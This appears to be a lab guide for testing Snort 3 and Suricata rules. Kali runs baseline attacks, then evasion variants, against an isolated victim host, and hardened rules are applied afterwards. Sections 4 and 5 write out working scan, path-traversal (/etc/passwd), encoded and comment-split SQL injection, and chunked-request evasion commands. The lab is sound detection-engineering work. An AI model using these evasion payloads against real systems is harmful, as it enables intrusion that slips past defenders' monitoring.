# Real Network Lab Setup — Ubuntu/Snort 3/Suricata + Kali

For a submission that needs live packet-capture evidence in addition to the interactive Node.js/TypeScript workbench (`npm run dev`). You can run this either with `docker compose up -d` or across three isolated VMs.

## 1. Lab Topology

| Host / Container | Role | Notes |
|---|---|---|
| **Sensor** | Ubuntu 22.04 with Snort 3 or Suricata (or `snort3-sensor` in `docker-compose.yml`) | Inline, or on a SPAN/mirror port of an internal virtual switch |
| **Attacker** | Kali Linux | Uses standard tools: `nmap`, `ping`, `curl`, `hping3`, `fragroute` |
| **Victim / Target** | Lightweight web host (or `victim-server` in `docker-compose.yml`) | Serves HTTP on port 80 / 8080 (e.g., Apache/Nginx or DVWA) |

All hosts sit on the same isolated internal/host-only network segment.

## 2. Option A: One-Command Docker Sensor Topology

```bash
docker compose up -d
docker logs -f snort3_sensor
node scripts/live-lab-runner.mjs --target http://localhost:8080
```

This starts `workbench` (port `3000`), `victim-server` (port `8080`), and `snort3-sensor` loading `snort_rules/snort.lua` and `snort_rules/tuned.rules`.

## 3. Option B: Install Suricata or Snort 3 on Ubuntu Sensor VM

```bash
sudo apt update && sudo apt install -y suricata
sudo suricata-update
```

Copy rules from `snort_rules/` onto the sensor VM (or export your customized rule set directly from the workbench via **Export Snort Bundle**):

```bash
sudo cp snort_rules/naive.rules /etc/suricata/rules/custom.rules
```

Reference `custom.rules` in `/etc/suricata/suricata.yaml` under `rule-files:`, then restart and watch alerts:

```bash
sudo systemctl restart suricata
tail -f /var/log/suricata/fast.log
```

For Snort 3:
```bash
sudo snort -c snort_rules/snort.lua -R snort_rules/naive.rules -i <interface> -A alert_fast
```

## 4. Run Baseline Attacks from Kali (Confirm Naive Detection)

```bash
# 1. Raw TCP SYN scan — trips SYN rule
sudo nmap -sS -p 1-100 <TARGET_IP>

# 2. Oversized ICMP payload (>64 bytes) — trips dsize:>64 rule
ping -c 2 -s 128 <TARGET_IP>

# 3. Cleartext /etc/passwd & SQLi strings — trips raw content rules
curl "http://<TARGET_IP>/etc/passwd"
curl "http://<TARGET_IP>/login.php?user=' UNION SELECT username,password FROM users-- -"
```

Confirm each baseline attack produces an alert in `fast.log`.

## 5. Apply Evasion Techniques & Re-Test (Confirm Naive Bypass)

```bash
# 1. Fragmented SYN scan (8-byte IP fragments)
sudo nmap -sS -f -p 1-100 <TARGET_IP>

# 2. Slow stealth SYN scan (evades high-rate thresholds or floods naive single-SYN logs)
sudo nmap -sS -T1 --scan-delay 10s -p 20-30 <TARGET_IP>

# 3. Fragmented oversized ICMP payload
ping -c 2 -s 500 -M dont <TARGET_IP>

# 4. URL-encoded & double-URL-encoded LFI
curl -g "http://<TARGET_IP>/%2f%65%74%63%2f%70%61%73%73%77%64"
curl -g "http://<TARGET_IP>/%252f%2565%2574%2563%252f%2570%2561%2573%2573%2577%2564"

# 5. Relative path traversal obfuscation
curl --path-as-is "http://<TARGET_IP>/./etc/tmp/../passwd"

# 6. Inline-comment SQLi
curl -g "http://<TARGET_IP>/login.php?user=' UN/**/ION SE/**/LECT username,password FROM users-- -"

# 7. Chunked HTTP/1.1 POST splitting cmd.exe
curl -X POST "http://<TARGET_IP>/exec" \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Type: text/plain" \
  --data-binary "cmd.exe"

# 8. Optional TCP stream segmentation via fragroute
sudo apt install -y fragroute
fragroute <TARGET_IP>
```

Record which evasion attempts produce **no** alert against `naive.rules`.

## 6. Remediation Pass (Switch to `tuned.rules` + `snort.lua`)

Reload Snort 3 with hardened rules and active inspectors (`stream_ip`, `stream_tcp`, `http_inspect`):

```bash
sudo snort -c snort_rules/snort.lua -R snort_rules/tuned.rules -i <interface> -A alert_fast
```

Re-run Step 5 and confirm alerts are restored. You can mirror the exact same before/after inspector behavior locally in the browser workbench (`npm run dev` -> `http://localhost:3000/`), run the CLI audit (`node scripts/live-lab-runner.mjs --workbench http://localhost:3000`), and verify it programmatically with `npm test`.
